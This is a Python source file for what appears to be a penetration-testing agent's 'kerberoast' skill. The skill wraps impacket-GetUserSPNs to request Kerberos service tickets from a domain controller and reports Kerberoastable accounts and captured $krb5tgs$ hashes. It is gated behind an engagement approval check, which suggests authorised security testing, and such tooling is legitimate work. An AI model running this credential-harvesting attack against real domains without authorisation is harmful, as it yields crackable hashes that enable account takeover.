from __future__ import annotations

import subprocess

from ..base import Skill, SkillContext, SkillResult, SkillRisk


class KerberoastSkill(Skill):
    name = "kerberoast"
    description = "Identify Kerberoastable accounts and request service tickets"
    risk = SkillRisk.HIGH
    requires_approval = True

    def execute(
        self,
        target: str,
        context: SkillContext,
        domain: str,
        username: str,
        password: str,
        **kwargs,
    ) -> SkillResult:
        action = "skill_kerberoast"
        context.policy.require_approval(
            action,
            target,
            agent=context.agent,
            engagement=context.engagement,
            skill_requires_approval=self.requires_approval,
        )

        findings = []
        errors = []

        try:
            result = subprocess.run(
                [
                    "impacket-GetUserSPNs",
                    f"{domain}/{username}:{password}",
                    "-dc-ip", target,
                    "-request",
                ],
                capture_output=True,
                text=True,
                timeout=60,
            )

            if result.returncode == 0:
                lines = result.stdout.splitlines()
                spn_accounts = [
                    line for line in lines
                    if "$" not in line and "CN=" in line or "samaccountname" in line.lower()
                ]
                if spn_accounts:
                    findings.append({
                        "type": "kerberoastable_accounts",
                        "domain": domain,
                        "dc": target,
                        "accounts": spn_accounts,
                        "severity": "high",
                    })

                # Check for hashes in output
                if "$krb5tgs$" in result.stdout:
                    findings.append({
                        "type": "kerberoast_hashes",
                        "domain": domain,
                        "count": result.stdout.count("$krb5tgs$"),
                        "severity": "critical",
                    })
            else:
                errors.append(f"GetUserSPNs failed: {result.stderr.strip()}")

        except FileNotFoundError:
            errors.append("impacket-GetUserSPNs not found - install impacket")
        except Exception as exc:
            errors.append(f"Kerberoast failed - {exc}")

        return SkillResult(
            success=len(errors) == 0,
            skill_name=self.name,
            target=target,
            data={"domain": domain},
            findings=findings,
            errors=errors,
        )